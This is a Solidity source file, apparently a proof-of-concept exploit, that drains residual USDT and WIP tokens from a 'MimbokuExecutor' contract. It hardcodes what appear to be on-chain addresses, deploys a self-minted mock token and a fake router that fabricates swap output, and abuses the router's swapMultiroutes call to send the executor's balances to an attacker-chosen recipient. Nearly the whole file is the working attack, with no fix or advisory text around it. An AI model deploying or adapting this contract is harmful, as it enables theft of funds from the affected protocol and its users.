// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

interface IERC20B {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface IMimbokuRouter {
    struct SwapRoute {
        address routerAddress;
        uint8 poolType; // 0 = V2 branch, 1 = V3 branch
        address tokenIn;
        address tokenOut;
        uint24 fee;
    }

    struct ExactInputParams {
        SwapRoute[] swapRoutes;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
    }

    function swapMultiroutes(ExactInputParams[] calldata params) external;
}

/// @dev Self-minted ERC-20 used as the worthless route input token.
contract MockTokenB {
    string public constant symbol = "MOCK";
    string public constant name = "MOCK";
    uint8 public constant decimals = 18;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 a = allowance[from][msg.sender];
        require(a >= amount, "allowance");
        allowance[from][msg.sender] = a - amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

/// @dev Malicious route target: returns caller-chosen amounts without delivering any real token.
contract FakeRouteRouter {
    mapping(address => uint256) public fakeOutFor;

    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    function setFakeOut(address tokenOut, uint256 amount) external {
        fakeOutFor[tokenOut] = amount;
    }

    function exactInputSingle(ExactInputSingleParams calldata p) external view returns (uint256) {
        return fakeOutFor[p.tokenOut];
    }

    function swapExactTokensForTokens(uint256, uint256, address[] calldata path, address, uint256)
        external
        view
        returns (uint256[] memory amounts)
    {
        amounts = new uint256[](2);
        amounts[0] = 0;
        amounts[1] = fakeOutFor[path[path.length - 1]];
    }
}

/// @notice Unprivileged, atomic drain of MimbokuExecutor residual USDT/WIP via MimbokuRouter.swapMultiroutes.
/// @dev Requires no capital other than gas: mock input token is self-minted and the fake route target
///      fabricates the executor's own token balances as amountOut.
contract MimbokuDrainer {
    address public constant ROUTER = 0x852143a47Ac710a851B5117Cbb927bdcd3744e64;
    address public constant EXECUTOR = 0x0fe03B89E33A1d8bebEBe1587Be7D6Da154AAb7f;
    address public constant USDT = 0x674843C06FF83502ddb4D37c2E09C01cdA38cbc8;
    address public constant WIP = 0x1514000000000000000000000000000000000000;

    function attack(address recipient) external returns (uint256 usdtGain, uint256 wipGain) {
        uint256 usdtBal = IERC20B(USDT).balanceOf(EXECUTOR);
        uint256 wipBal = IERC20B(WIP).balanceOf(EXECUTOR);

        MockTokenB mock = new MockTokenB();
        FakeRouteRouter fake = new FakeRouteRouter();
        mock.mint(address(this), 1e18);
        mock.approve(ROUTER, type(uint256).max);
        fake.setFakeOut(USDT, usdtBal);
        fake.setFakeOut(WIP, wipBal);

        IMimbokuRouter.ExactInputParams[] memory ps = new IMimbokuRouter.ExactInputParams[](2);

        IMimbokuRouter.SwapRoute[] memory r0 = new IMimbokuRouter.SwapRoute[](1);
        r0[0] = IMimbokuRouter.SwapRoute({
            routerAddress: address(fake),
            poolType: 1,
            tokenIn: address(mock),
            tokenOut: USDT,
            fee: 0
        });
        ps[0] = IMimbokuRouter.ExactInputParams({
            swapRoutes: r0,
            recipient: address(this),
            deadline: block.timestamp + 600,
            amountIn: 1,
            amountOutMinimum: 0
        });

        IMimbokuRouter.SwapRoute[] memory r1 = new IMimbokuRouter.SwapRoute[](1);
        r1[0] = IMimbokuRouter.SwapRoute({
            routerAddress: address(fake),
            poolType: 0,
            tokenIn: address(mock),
            tokenOut: WIP,
            fee: 0
        });
        ps[1] = IMimbokuRouter.ExactInputParams({
            swapRoutes: r1,
            recipient: address(this),
            deadline: block.timestamp + 600,
            amountIn: 1,
            amountOutMinimum: 0
        });

        uint256 u0 = IERC20B(USDT).balanceOf(address(this));
        uint256 w0 = IERC20B(WIP).balanceOf(address(this));
        IMimbokuRouter(ROUTER).swapMultiroutes(ps);
        usdtGain = IERC20B(USDT).balanceOf(address(this)) - u0;
        wipGain = IERC20B(WIP).balanceOf(address(this)) - w0;
        if (usdtGain > 0) require(IERC20B(USDT).transfer(recipient, usdtGain), "USDT transfer");
        if (wipGain > 0) require(IERC20B(WIP).transfer(recipient, wipGain), "WIP transfer");
    }
}
